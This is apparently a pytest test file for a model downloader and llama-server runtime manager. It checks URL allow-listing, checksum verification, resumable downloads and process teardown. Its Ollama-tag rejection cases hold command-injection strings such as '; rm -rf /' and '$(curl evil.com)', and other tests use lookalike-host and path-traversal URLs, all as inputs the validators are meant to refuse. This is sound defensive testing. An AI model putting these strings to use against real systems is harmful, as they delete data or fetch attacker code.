"""Unit tests for safe dual-backend model downloader and runtime lifecycle manager."""

import hashlib
import io
import json
import subprocess
from pathlib import Path
from typing import Any

import httpx
import pytest
from rich.console import Console

from kantan.config import KantanConfig
from kantan.inference.downloader import (
    ALLOWED_HF_HOSTS,
    build_download_plan,
    check_disk_headroom,
    download_gguf_model,
    download_ollama_model,
    execute_download_plan,
    validate_download_url,
    validate_ollama_tag,
    validate_redirect_url,
)
from kantan.inference.models import (
    GIB,
    CatalogModel,
    DownloadFileSpec,
    DownloadPlan,
    FitCandidate,
    FitTier,
    HardwareProfile,
    MemoryBreakdown,
    ModelSource,
    QuantVariant,
    RunMode,
)
from kantan.inference.runtime_mgr import (
    RuntimeManager,
    build_llama_server_command,
    save_env_defaults,
)


def _make_candidate(
    *,
    has_vision: bool = True,
    source: ModelSource = ModelSource.CURATED,
    mmproj_filename: str | None = "mmproj-model-f16.gguf",
    gpu_layers: int = -1,
    use_cpu_moe: bool = False,
    context_tokens: int = 32768,
    recommended_backend: str = "gguf",
) -> FitCandidate:
    """Build a deterministic FitCandidate fixture for download and runtime tests."""
    variant = QuantVariant(
        quant="Q4_K_M",
        weights_gb=4.5,
        gguf_filename="Qwen2.5-VL-7B-Q4_K_M.gguf",
        gguf_sha256="a" * 64,
        ollama_tag="qwen2.5vl:7b",
        size_bytes=4_500_000_000,
    )
    model = CatalogModel(
        id="qwen2.5-vl-7b",
        name="Qwen2.5-VL 7B",
        family="qwen2.5-vl",
        params_b=7.0,
        has_vision=has_vision,
        mmproj_gb=0.6 if mmproj_filename else 0.0,
        mmproj_filename=mmproj_filename,
        mmproj_sha256="b" * 64 if mmproj_filename else None,
        ollama_tag="qwen2.5vl:7b",
        hf_repo="unsloth/Qwen2.5-VL-7B-Instruct-GGUF",
        source=source,
        variants=[variant],
    )
    memory = MemoryBreakdown(
        weights_gb=4.5,
        mmproj_gb=0.6 if mmproj_filename else 0.0,
        kv_cache_gb=1.2,
        overhead_gb=0.8,
        total_gb=7.1,
        vram_used_gb=7.1,
        ram_used_gb=0.0,
        context_tokens=context_tokens,
    )
    return FitCandidate(
        model=model,
        selected_variant=variant,
        fit_tier=FitTier.PERFECT,
        run_mode=RunMode.GPU_FULL,
        score=92,
        memory=memory,
        download_gb=5.1,
        est_tok_s=45.0,
        est_step_latency="~1.5s",
        gpu_layers=gpu_layers,
        use_cpu_moe=use_cpu_moe,
        recommended_backend=recommended_backend,  # type: ignore[arg-type]
        available_backends=["ollama", "gguf"],
    )


def _make_config() -> KantanConfig:
    """Build an isolated KantanConfig without relying on home `.env` files."""
    return KantanConfig(
        base_url="http://127.0.0.1:8080/v1",
        model="initial-model",
        api_key="test-key",
    )


class _FakePopen:
    """Controllable stand-in for `subprocess.Popen` used in RuntimeManager unit tests."""

    def __init__(
        self,
        cmd: list[str],
        *,
        pid: int = 4242,
        exit_code: int | None = None,
        stderr_bytes: bytes = b"",
        ignore_terminate: bool = False,
    ) -> None:
        self.cmd = cmd
        self.pid = pid
        self._exit_code = exit_code
        self.stderr = io.BytesIO(stderr_bytes)
        self.stdout = None
        self.stdin = None
        self.terminated = False
        self.killed = False
        self._ignore_terminate = ignore_terminate

    def poll(self) -> int | None:
        return self._exit_code

    def terminate(self) -> None:
        self.terminated = True
        if not self._ignore_terminate:
            self._exit_code = 0

    def kill(self) -> None:
        self.killed = True
        self._exit_code = -9

    def wait(self, timeout: float | None = None) -> int:
        if self._exit_code is None:
            raise subprocess.TimeoutExpired(self.cmd, timeout or 1.0)
        return self._exit_code


# ---------------------------------------------------------------------------
# 1. URL & Ollama tag validators + Disk headroom checks
# ---------------------------------------------------------------------------


def test_validate_download_url_accepts_valid_hf_gguf() -> None:
    assert "huggingface.co" in ALLOWED_HF_HOSTS
    validate_download_url(
        "https://huggingface.co/unsloth/Qwen2.5-VL-7B-GGUF/resolve/main/model-Q4_K_M.gguf"
    )
    validate_download_url(
        "https://www.huggingface.co/owner/repo/resolve/main/nested/MMPROJ.GGUF"
    )


@pytest.mark.parametrize(
    "bad_url",
    [
        "",
        "http://huggingface.co/owner/repo/resolve/main/model.gguf",
        "ftp://huggingface.co/owner/repo/resolve/main/model.gguf",
        "https://evil.example.com/owner/repo/resolve/main/model.gguf",
        "https://huggingface.co.evil.com/owner/repo/model.gguf",
        "https://user:pass@huggingface.co/owner/repo/resolve/main/model.gguf",
        "https://huggingface.co/owner/repo/resolve/main/weights.pkl",
        "https://huggingface.co/owner/repo/resolve/main/weights.bin",
        "https://huggingface.co/owner/repo/resolve/main/model.gguf.exe",
        "https://huggingface.co/owner/repo/resolve/main/.gguf",
        "https://huggingface.co/owner/repo/resolve/main/../../escape.gguf",
        "https://huggingface.co/owner/repo/resolve/main/%2e%2e/escape.gguf",
        "https://huggingface.co/owner/repo/resolve/main/bad\\path.gguf",
        "https://huggingface.co/owner/repo/resolve/main/model.gguf\n",
    ],
)
def test_validate_download_url_rejects_unsafe_urls(bad_url: str) -> None:
    with pytest.raises(ValueError):
        validate_download_url(bad_url)


def test_validate_redirect_url_allows_hf_cdns_and_blocks_others() -> None:
    validate_redirect_url("https://cdn-lfs.hf.co/repos/abc123?sig=xyz")
    validate_redirect_url("https://cdn-lfs-us-1.hf.co/repos/abc123")
    validate_redirect_url("https://cas-bridge.xethub.hf.co/xet-bridge-us/blob")
    validate_redirect_url("https://cdn-lfs.huggingface.co/repos/abc123")

    for bad in (
        "http://cdn-lfs.hf.co/repos/abc123",
        "https://evil.com/model.gguf",
        "https://127.0.0.1/model.gguf",
        "https://cas-bridge.xethub.hf.co.evil.com/blob",
    ):
        with pytest.raises(ValueError):
            validate_redirect_url(bad)


@pytest.mark.parametrize(
    "good_tag",
    [
        "qwen2.5vl:7b",
        "llama3.2-vision:11b-instruct-q4_K_M",
        "hf.co/unsloth/Qwen2.5-VL-7B-GGUF:Q4_K_M",
        "llava",
    ],
)
def test_validate_ollama_tag_accepts_safe_tags(good_tag: str) -> None:
    validate_ollama_tag(good_tag)


@pytest.mark.parametrize(
    "bad_tag",
    [
        "",
        "; rm -rf /",
        "qwen2.5vl:7b; rm -rf /",
        "qwen2.5vl 7b",
        "qwen`whoami`:7b",
        "$(curl evil.com)",
        "-leading-dash:7b",
        "qwen2.5vl:7b\n",
        "a" * 129,
    ],
)
def test_validate_ollama_tag_rejects_unsafe_tags(bad_tag: str) -> None:
    with pytest.raises(ValueError):
        validate_ollama_tag(bad_tag)


def test_check_disk_headroom_pass_and_fail() -> None:
    required = 4 * GIB
    exact_needed = int(required * 1.25) + 2 * GIB

    ok_exact, msg_exact = check_disk_headroom(required, exact_needed)
    assert ok_exact is True
    assert "OK" in msg_exact

    ok_low, msg_low = check_disk_headroom(required, exact_needed - 1)
    assert ok_low is False
    assert "Insufficient" in msg_low


# ---------------------------------------------------------------------------
# 2. build_download_plan
# ---------------------------------------------------------------------------


def test_build_download_plan_gguf_includes_mmproj_and_warnings(tmp_path: Path) -> None:
    cand = _make_candidate(
        has_vision=False,
        source=ModelSource.HF_COMMUNITY,
        mmproj_filename="mmproj-f16.gguf",
    )
    hw = HardwareProfile(platform="windows", disk_free_bytes=50 * GIB)

    plan = build_download_plan(cand, hw, models_dir=tmp_path, backend="gguf")

    assert plan.backend == "gguf"
    assert plan.disk_ok is True
    assert len(plan.files) == 2
    assert plan.files[0].role == "model"
    assert plan.files[0].url.startswith("https://huggingface.co/")
    assert plan.files[0].url.endswith(".gguf")
    assert plan.files[1].role == "mmproj"
    assert plan.files[1].filename == "mmproj-f16.gguf"
    assert Path(plan.destination_dir).parent == tmp_path
    assert any("[No Vision]" in w for w in plan.warnings)
    assert any("[HF Community]" in w for w in plan.warnings)


def test_build_download_plan_ollama_and_low_disk(tmp_path: Path) -> None:
    cand = _make_candidate(recommended_backend="ollama")
    hw = HardwareProfile(platform="windows", disk_free_bytes=1 * GIB)

    plan = build_download_plan(cand, hw, models_dir=tmp_path)

    assert plan.backend == "ollama"
    assert plan.ollama_tag == "qwen2.5vl:7b"
    assert plan.disk_ok is False
    assert any("Insufficient disk space" in w for w in plan.warnings)


# ---------------------------------------------------------------------------
# 3. GGUF downloads: full + mmproj, redirect, resume (206), SHA mismatch, cancel
# ---------------------------------------------------------------------------


def test_download_gguf_model_full_with_mmproj_and_manifest(tmp_path: Path) -> None:
    model_bytes = b"GGUF" + b"model-weights-payload-" * 500
    mmproj_bytes = b"GGUF" + b"mmproj-vision-payload-" * 200
    model_sha = hashlib.sha256(model_bytes).hexdigest()
    mmproj_sha = hashlib.sha256(mmproj_bytes).hexdigest()

    model_url = "https://huggingface.co/unsloth/test-repo/resolve/main/test-q4.gguf"
    mmproj_url = "https://huggingface.co/unsloth/test-repo/resolve/main/mmproj-f16.gguf"
    cdn_url = "https://cas-bridge.xethub.hf.co/xet-bridge-us/signed-model-blob"

    def handler(request: httpx.Request) -> httpx.Response:
        url = str(request.url)
        if url == model_url:
            return httpx.Response(302, headers={"Location": cdn_url})
        if url == cdn_url:
            return httpx.Response(
                200,
                content=model_bytes,
                headers={"Content-Length": str(len(model_bytes))},
            )
        if url == mmproj_url:
            return httpx.Response(
                200,
                content=mmproj_bytes,
                headers={"Content-Length": str(len(mmproj_bytes))},
            )
        return httpx.Response(404)

    dest_dir = tmp_path / "qwen-test"
    plan = DownloadPlan(
        model_id="qwen2.5-vl-7b",
        display_name="Qwen2.5-VL 7B",
        backend="gguf",
        hf_repo="unsloth/test-repo",
        quant="Q4_K_M",
        files=[
            DownloadFileSpec(
                role="model",
                url=model_url,
                filename="test-q4.gguf",
                expected_bytes=len(model_bytes),
                expected_sha256=model_sha,
            ),
            DownloadFileSpec(
                role="mmproj",
                url=mmproj_url,
                filename="mmproj-f16.gguf",
                expected_bytes=len(mmproj_bytes),
                expected_sha256=mmproj_sha,
            ),
        ],
        total_bytes=len(model_bytes) + len(mmproj_bytes),
        destination_dir=str(dest_dir),
        disk_free_bytes=50 * GIB,
        disk_ok=True,
    )

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        result = execute_download_plan(plan, console=Console(file=io.StringIO()), client=client)

    assert result.ok is True
    assert result.backend == "gguf"
    assert result.bytes_downloaded == len(model_bytes) + len(mmproj_bytes)
    assert result.gguf_path is not None and Path(result.gguf_path).read_bytes() == model_bytes
    assert result.mmproj_path is not None and Path(result.mmproj_path).read_bytes() == mmproj_bytes
    assert not (dest_dir / "test-q4.gguf.part").exists()
    assert not (dest_dir / "mmproj-f16.gguf.part").exists()

    assert result.manifest_path is not None
    manifest = json.loads(Path(result.manifest_path).read_text(encoding="utf-8"))
    assert manifest["model_id"] == "qwen2.5-vl-7b"
    assert manifest["display_name"] == "Qwen2.5-VL 7B"
    assert manifest["quantization"] == "Q4_K_M"
    assert manifest["hf_repo"] == "unsloth/test-repo"
    assert manifest["gguf_path"] == result.gguf_path
    assert manifest["mmproj_path"] == result.mmproj_path
    assert manifest["size_bytes"] == len(model_bytes)
    assert manifest["mmproj_size_bytes"] == len(mmproj_bytes)
    assert manifest["sha256"] == model_sha
    assert manifest["has_vision"] is True
    assert isinstance(manifest["downloaded_at"], str) and "T" in manifest["downloaded_at"]


def test_download_gguf_model_resumes_part_with_206_and_verifies_full_sha256(
    tmp_path: Path,
) -> None:
    prefix = b"GGUF-PREFIX-" * 100
    suffix = b"GGUF-SUFFIX-" * 150
    full_payload = prefix + suffix
    full_sha = hashlib.sha256(full_payload).hexdigest()

    dest_dir = tmp_path / "resumed-model"
    dest_dir.mkdir(parents=True)
    part_path = dest_dir / "model.gguf.part"
    part_path.write_bytes(prefix)

    seen_ranges: list[str | None] = []
    model_url = "https://huggingface.co/owner/repo/resolve/main/model.gguf"

    def handler(request: httpx.Request) -> httpx.Response:
        seen_ranges.append(request.headers.get("Range"))
        assert request.headers.get("Range") == f"bytes={len(prefix)}-"
        return httpx.Response(
            206,
            content=suffix,
            headers={
                "Content-Length": str(len(suffix)),
                "Content-Range": f"bytes {len(prefix)}-{len(full_payload) - 1}/{len(full_payload)}",
            },
        )

    plan = DownloadPlan(
        model_id="resume-test",
        display_name="Resume Test",
        backend="gguf",
        hf_repo="owner/repo",
        quant="Q4_K_M",
        files=[
            DownloadFileSpec(
                role="model",
                url=model_url,
                filename="model.gguf",
                expected_bytes=len(full_payload),
                expected_sha256=full_sha,
            )
        ],
        total_bytes=len(full_payload),
        destination_dir=str(dest_dir),
        disk_free_bytes=20 * GIB,
        disk_ok=True,
    )

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        result = download_gguf_model(plan, client=client)

    assert result.ok is True
    assert seen_ranges == [f"bytes={len(prefix)}-"]
    assert result.bytes_downloaded == len(suffix)
    assert not part_path.exists()
    final_path = dest_dir / "model.gguf"
    assert final_path.read_bytes() == full_payload
    manifest = json.loads((dest_dir / "manifest.json").read_text(encoding="utf-8"))
    assert manifest["sha256"] == full_sha
    assert manifest["size_bytes"] == len(full_payload)
    assert manifest["has_vision"] is False


def test_download_gguf_model_restarts_when_server_returns_200_for_part(tmp_path: Path) -> None:
    full_payload = b"FRESH-FULL-PAYLOAD" * 50
    full_sha = hashlib.sha256(full_payload).hexdigest()

    dest_dir = tmp_path / "restart-model"
    dest_dir.mkdir(parents=True)
    (dest_dir / "model.gguf.part").write_bytes(b"stale-partial-bytes")

    model_url = "https://huggingface.co/owner/repo/resolve/main/model.gguf"

    def handler(request: httpx.Request) -> httpx.Response:
        assert request.headers.get("Range") is not None
        return httpx.Response(200, content=full_payload)

    plan = DownloadPlan(
        model_id="restart-test",
        display_name="Restart Test",
        backend="gguf",
        hf_repo="owner/repo",
        quant="Q4_K_M",
        files=[
            DownloadFileSpec(
                role="model",
                url=model_url,
                filename="model.gguf",
                expected_bytes=len(full_payload),
                expected_sha256=full_sha,
            )
        ],
        total_bytes=len(full_payload),
        destination_dir=str(dest_dir),
        disk_free_bytes=20 * GIB,
        disk_ok=True,
    )

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        result = download_gguf_model(plan, client=client)

    assert result.ok is True
    assert (dest_dir / "model.gguf").read_bytes() == full_payload


def test_download_gguf_model_rejects_sha256_mismatch_and_cleans_part(tmp_path: Path) -> None:
    corrupt_bytes = b"corrupted-payload-bytes"
    dest_dir = tmp_path / "corrupt-model"
    model_url = "https://huggingface.co/owner/repo/resolve/main/model.gguf"

    def handler(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, content=corrupt_bytes)

    plan = DownloadPlan(
        model_id="sha-fail",
        display_name="SHA Fail",
        backend="gguf",
        hf_repo="owner/repo",
        quant="Q4_K_M",
        files=[
            DownloadFileSpec(
                role="model",
                url=model_url,
                filename="model.gguf",
                expected_bytes=len(corrupt_bytes),
                expected_sha256="0" * 64,
            )
        ],
        total_bytes=len(corrupt_bytes),
        destination_dir=str(dest_dir),
        disk_free_bytes=20 * GIB,
        disk_ok=True,
    )

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        result = download_gguf_model(plan, client=client)

    assert result.ok is False
    assert result.error is not None and "SHA-256 mismatch" in result.error
    assert not (dest_dir / "model.gguf.part").exists()
    assert not (dest_dir / "model.gguf").exists()
    assert not (dest_dir / "manifest.json").exists()


def test_download_gguf_model_blocks_unsafe_redirect(tmp_path: Path) -> None:
    dest_dir = tmp_path / "bad-redirect"
    model_url = "https://huggingface.co/owner/repo/resolve/main/model.gguf"

    def handler(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(302, headers={"Location": "http://evil.example.com/model.gguf"})

    plan = DownloadPlan(
        model_id="redirect-fail",
        display_name="Redirect Fail",
        backend="gguf",
        hf_repo="owner/repo",
        quant="Q4_K_M",
        files=[DownloadFileSpec(role="model", url=model_url, filename="model.gguf")],
        total_bytes=1024,
        destination_dir=str(dest_dir),
        disk_free_bytes=20 * GIB,
        disk_ok=True,
    )

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        result = download_gguf_model(plan, client=client)

    assert result.ok is False
    assert result.error is not None and "https://" in result.error


def test_download_gguf_model_preserves_part_on_keyboard_interrupt(tmp_path: Path) -> None:
    dest_dir = tmp_path / "interrupted"
    model_url = "https://huggingface.co/owner/repo/resolve/main/model.gguf"

    class InterruptingStream(httpx.SyncByteStream):
        def __iter__(self) -> Any:
            yield b"partial-data-before-ctrl-c"
            raise KeyboardInterrupt()

    def handler(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, stream=InterruptingStream())

    plan = DownloadPlan(
        model_id="cancel-test",
        display_name="Cancel Test",
        backend="gguf",
        hf_repo="owner/repo",
        quant="Q4_K_M",
        files=[DownloadFileSpec(role="model", url=model_url, filename="model.gguf")],
        total_bytes=1024,
        destination_dir=str(dest_dir),
        disk_free_bytes=20 * GIB,
        disk_ok=True,
    )

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        result = download_gguf_model(plan, client=client)

    assert result.ok is False
    assert result.cancelled is True
    assert (dest_dir / "model.gguf.part").read_bytes() == b"partial-data-before-ctrl-c"
    assert not (dest_dir / "model.gguf").exists()


def test_download_gguf_model_rejects_low_disk_before_touching_disk(tmp_path: Path) -> None:
    dest_dir = tmp_path / "never-created"
    plan = DownloadPlan(
        model_id="low-disk",
        display_name="Low Disk",
        backend="gguf",
        hf_repo="owner/repo",
        quant="Q4_K_M",
        files=[
            DownloadFileSpec(
                role="model",
                url="https://huggingface.co/owner/repo/resolve/main/model.gguf",
                filename="model.gguf",
                expected_bytes=4 * GIB,
            )
        ],
        total_bytes=4 * GIB,
        destination_dir=str(dest_dir),
        disk_free_bytes=1 * GIB,
        disk_ok=False,
    )

    result = download_gguf_model(plan)

    assert result.ok is False
    assert result.error is not None and "Insufficient disk space" in result.error
    assert not dest_dir.exists()


# ---------------------------------------------------------------------------
# 4. Ollama streaming pull & CLI fallback
# ---------------------------------------------------------------------------


def test_download_ollama_model_streams_ndjson_progress() -> None:
    ndjson_lines = "\n".join(
        [
            json.dumps({"status": "pulling manifest"}),
            json.dumps(
                {"status": "pulling layer", "digest": "sha256:aaa", "completed": 500, "total": 1000}
            ),
            json.dumps(
                {
                    "status": "pulling layer",
                    "digest": "sha256:aaa",
                    "completed": 1000,
                    "total": 1000,
                }
            ),
            json.dumps({"status": "verifying sha256 digest"}),
            json.dumps({"status": "success"}),
        ]
    )

    seen_payloads: list[dict[str, Any]] = []

    def handler(request: httpx.Request) -> httpx.Response:
        assert request.method == "POST"
        assert request.url.path == "/api/pull"
        seen_payloads.append(json.loads(request.content.decode("utf-8")))
        return httpx.Response(200, content=ndjson_lines.encode("utf-8"))

    plan = DownloadPlan(
        model_id="qwen2.5-vl-7b",
        display_name="Qwen2.5-VL 7B",
        backend="ollama",
        ollama_tag="qwen2.5vl:7b",
        quant="Q4_K_M",
        total_bytes=1000,
    )

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        result = execute_download_plan(plan, console=Console(file=io.StringIO()), client=client)

    assert result.ok is True
    assert result.backend == "ollama"
    assert result.ollama_tag == "qwen2.5vl:7b"
    assert result.bytes_downloaded == 1000
    assert seen_payloads == [{"name": "qwen2.5vl:7b", "stream": True}]


def test_download_ollama_model_fallback_to_cli_when_api_unreachable(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    def failing_handler(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("connection refused", request=request)

    recorded_calls: list[tuple[list[str], bool]] = []

    def fake_run(cmd: list[str], **kwargs: Any) -> subprocess.CompletedProcess[str]:
        recorded_calls.append((cmd, kwargs.get("shell", False)))
        return subprocess.CompletedProcess(cmd, 0, stdout="success", stderr="")

    monkeypatch.setattr("kantan.inference.downloader._safe_which", lambda _b: "/usr/bin/ollama")
    monkeypatch.setattr("kantan.inference.downloader.subprocess.run", fake_run)

    plan = DownloadPlan(
        model_id="qwen2.5-vl-7b",
        display_name="Qwen2.5-VL 7B",
        backend="ollama",
        ollama_tag="qwen2.5vl:7b",
        quant="Q4_K_M",
        total_bytes=2048,
    )

    with httpx.Client(transport=httpx.MockTransport(failing_handler)) as client:
        result = download_ollama_model(plan, client=client)

    assert result.ok is True
    assert recorded_calls == [(["/usr/bin/ollama", "pull", "qwen2.5vl:7b"], False)]

    # When an interactive Console is passed, CLI fallback must stream live (capture_output not set)
    stream_kwargs: list[dict[str, Any]] = []

    def fake_run_stream(cmd: list[str], **kwargs: Any) -> subprocess.CompletedProcess[str]:
        stream_kwargs.append(dict(kwargs))
        return subprocess.CompletedProcess(cmd, 0)

    monkeypatch.setattr("kantan.inference.downloader.subprocess.run", fake_run_stream)
    buf = io.StringIO()
    with httpx.Client(transport=httpx.MockTransport(failing_handler)) as client:
        res_live = download_ollama_model(plan, console=Console(file=buf), client=client)

    assert res_live.ok is True
    assert len(stream_kwargs) == 1
    assert stream_kwargs[0].get("capture_output") is not True
    assert "Pulling qwen2.5vl:7b" in buf.getvalue()


def test_download_ollama_model_fails_cleanly_without_api_or_cli(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    def failing_handler(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("connection refused", request=request)

    monkeypatch.setattr("kantan.inference.downloader._safe_which", lambda _b: None)

    plan = DownloadPlan(
        model_id="qwen2.5-vl-7b",
        display_name="Qwen2.5-VL 7B",
        backend="ollama",
        ollama_tag="qwen2.5vl:7b",
        quant="Q4_K_M",
    )

    with httpx.Client(transport=httpx.MockTransport(failing_handler)) as client:
        result = download_ollama_model(plan, client=client)

    assert result.ok is False
    assert result.error is not None and "unreachable" in result.error


# ---------------------------------------------------------------------------
# 5. build_llama_server_command & save_env_defaults
# ---------------------------------------------------------------------------


def test_build_llama_server_command_flags() -> None:
    cand = _make_candidate(gpu_layers=-1, use_cpu_moe=True, context_tokens=24576)
    cmd = build_llama_server_command(
        gguf_path=Path("/models/qwen.gguf"),
        mmproj_path=Path("/models/mmproj.gguf"),
        candidate=cand,
        executable="llama-server",
        port=8090,
    )

    assert cmd[0] == "llama-server"
    assert cmd[cmd.index("--host") + 1] == "127.0.0.1"
    assert cmd[cmd.index("--port") + 1] == "8090"
    assert cmd[cmd.index("-m") + 1] == str(Path("/models/qwen.gguf"))
    assert cmd[cmd.index("--mmproj") + 1] == str(Path("/models/mmproj.gguf"))
    assert cmd[cmd.index("-ngl") + 1] == "999"
    assert cmd[cmd.index("-c") + 1] == "24576"
    assert "--cpu-moe" in cmd


def test_build_llama_server_command_explicit_gpu_layers_and_defaults() -> None:
    cand = _make_candidate(gpu_layers=18, use_cpu_moe=False, context_tokens=16384)
    cmd = build_llama_server_command(gguf_path=Path("/models/m.gguf"), candidate=cand)
    assert cmd[cmd.index("-ngl") + 1] == "18"
    assert "--mmproj" not in cmd
    assert "--cpu-moe" not in cmd

    cmd_default = build_llama_server_command(gguf_path=Path("/models/m.gguf"))
    assert cmd_default[cmd_default.index("-ngl") + 1] == "999"
    assert cmd_default[cmd_default.index("-c") + 1] == "16384"


def test_save_env_defaults_preserves_comments_and_api_key(tmp_path: Path) -> None:
    env_path = tmp_path / "nested" / ".env"
    env_path.parent.mkdir(parents=True)
    env_path.write_text(
        "# Kantan user config\n"
        "# KANTAN_BASE_URL=http://commented-out\n"
        "KANTAN_API_KEY=sk-secret-value\n"
        "\n"
        "KANTAN_BASE_URL=http://127.0.0.1:8080/v1\n"
        "KANTAN_MAX_STEPS=40\n",
        encoding="utf-8",
    )

    returned = save_env_defaults(
        env_path,
        base_url="http://127.0.0.1:11434/v1",
        model="qwen2.5vl:7b",
    )

    assert returned == env_path
    lines = env_path.read_text(encoding="utf-8").splitlines()
    assert lines == [
        "# Kantan user config",
        "# KANTAN_BASE_URL=http://commented-out",
        "KANTAN_API_KEY=sk-secret-value",
        "",
        "KANTAN_BASE_URL=http://127.0.0.1:11434/v1",
        "KANTAN_MAX_STEPS=40",
        "KANTAN_MODEL=qwen2.5vl:7b",
    ]


def test_save_env_defaults_creates_new_file_with_parent_dirs(tmp_path: Path) -> None:
    env_path = tmp_path / "new_dir" / ".env"
    save_env_defaults(env_path, base_url="http://127.0.0.1:8080/v1", model="my-vlm")

    content = env_path.read_text(encoding="utf-8")
    assert content == "KANTAN_BASE_URL=http://127.0.0.1:8080/v1\nKANTAN_MODEL=my-vlm\n"


# ---------------------------------------------------------------------------
# 6. RuntimeManager activation & managed subprocess lifecycle
# ---------------------------------------------------------------------------


def test_runtime_manager_activate_ollama_and_endpoint() -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        assert str(request.url) == "http://127.0.0.1:11434/v1/models"
        return httpx.Response(200, json={"data": [{"id": "qwen2.5vl:7b"}]})

    cfg = _make_config()
    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        mgr = RuntimeManager(http_client=client)

        res = mgr.activate_ollama(cfg, "qwen2.5vl:7b", check_health=True)
        assert res.ok is True
        assert res.backend == "ollama"
        assert cfg.base_url == "http://127.0.0.1:11434/v1"
        assert cfg.model == "qwen2.5vl:7b"
        assert "qwen2.5vl:7b" in res.detail

        ep_res = mgr.activate_endpoint(cfg, "http://127.0.0.1:1234/v1/", "lmstudio-vlm")
        assert ep_res.ok is True
        assert ep_res.backend == "endpoint"
        assert cfg.base_url == "http://127.0.0.1:1234/v1"
        assert cfg.model == "lmstudio-vlm"


def test_runtime_manager_activate_gguf_manual_mode() -> None:
    cfg = _make_config()
    mgr = RuntimeManager()
    cand = _make_candidate(gpu_layers=-1, use_cpu_moe=True)

    res = mgr.activate_gguf(
        cfg,
        gguf_path=Path("/models/qwen2.5-vl-q4.gguf"),
        mmproj_path=Path("/models/mmproj-f16.gguf"),
        candidate=cand,
        start_server=False,
        port=8088,
    )

    assert res.ok is True
    assert res.backend == "gguf"
    assert res.managed_server_pid is None
    assert cfg.base_url == "http://127.0.0.1:8088/v1"
    assert cfg.model == "qwen2.5-vl-q4"
    assert "--host" in res.launch_command
    assert "127.0.0.1" in res.launch_command
    assert "--mmproj" in res.launch_command
    assert "--cpu-moe" in res.launch_command


def test_runtime_manager_activate_gguf_missing_binary(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("kantan.inference.runtime_mgr._safe_which", lambda _b: None)
    cfg = _make_config()
    mgr = RuntimeManager()

    res = mgr.activate_gguf(
        cfg,
        gguf_path=Path("/models/qwen.gguf"),
        start_server=True,
    )

    assert res.ok is False
    assert "not found" in res.detail
    assert len(res.launch_command) > 0


def test_runtime_manager_activate_gguf_spawn_poll_and_teardown(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    fake_procs: list[_FakePopen] = []

    def fake_popen(cmd: list[str], **kwargs: Any) -> _FakePopen:
        assert kwargs.get("shell") is False
        proc = _FakePopen(cmd, pid=9876, ignore_terminate=False)
        fake_procs.append(proc)
        return proc

    poll_attempts = 0

    def handler(request: httpx.Request) -> httpx.Response:
        nonlocal poll_attempts
        poll_attempts += 1
        assert str(request.url) == "http://127.0.0.1:8091/v1/models"
        if poll_attempts == 1:
            raise httpx.ConnectError("starting up", request=request)
        return httpx.Response(200, json={"data": [{"id": "qwen2.5-vl-q4"}]})

    monkeypatch.setattr("kantan.inference.runtime_mgr.subprocess.Popen", fake_popen)
    monkeypatch.setattr("kantan.inference.runtime_mgr.time.sleep", lambda _s: None)

    cfg = _make_config()
    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        mgr = RuntimeManager(http_client=client)
        res = mgr.activate_gguf(
            cfg,
            gguf_path=Path("/models/qwen2.5-vl-q4.gguf"),
            mmproj_path=Path("/models/mmproj.gguf"),
            start_server=True,
            port=8091,
            executable="/opt/llama/llama-server",
            ready_timeout=5.0,
        )

        assert res.ok is True
        assert res.managed_server_pid == 9876
        assert mgr.managed_pid == 9876
        assert mgr.managed_port == 8091
        assert poll_attempts == 2
        assert len(fake_procs) == 1

        # Clean teardown should terminate the process and be idempotent.
        mgr.stop_managed_server()
        assert fake_procs[0].terminated is True
        assert mgr.managed_pid is None
        mgr.stop_managed_server()


def test_runtime_manager_stop_falls_back_to_kill_and_handles_early_exit(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # 1) Early exit reports stderr snippet.
    def failing_popen(cmd: list[str], **kwargs: Any) -> _FakePopen:
        return _FakePopen(cmd, pid=1111, exit_code=1, stderr_bytes=b"CUDA out of memory")

    monkeypatch.setattr("kantan.inference.runtime_mgr.subprocess.Popen", failing_popen)
    cfg = _make_config()
    mgr = RuntimeManager()

    res = mgr.activate_gguf(
        cfg,
        gguf_path=Path("/models/big.gguf"),
        start_server=True,
        executable="/opt/llama/llama-server",
        ready_timeout=2.0,
    )
    assert res.ok is False
    assert "exited early" in res.detail
    assert "CUDA out of memory" in res.detail
    assert mgr.managed_pid is None

    # 2) Stubborn process that ignores terminate() gets killed cleanly.
    stubborn = _FakePopen(["llama-server"], pid=2222, ignore_terminate=True)
    mgr._proc = stubborn  # type: ignore[assignment]
    mgr._port = 8080
    mgr.stop_managed_server()
    assert stubborn.terminated is True
    assert stubborn.killed is True
    assert mgr.managed_pid is None
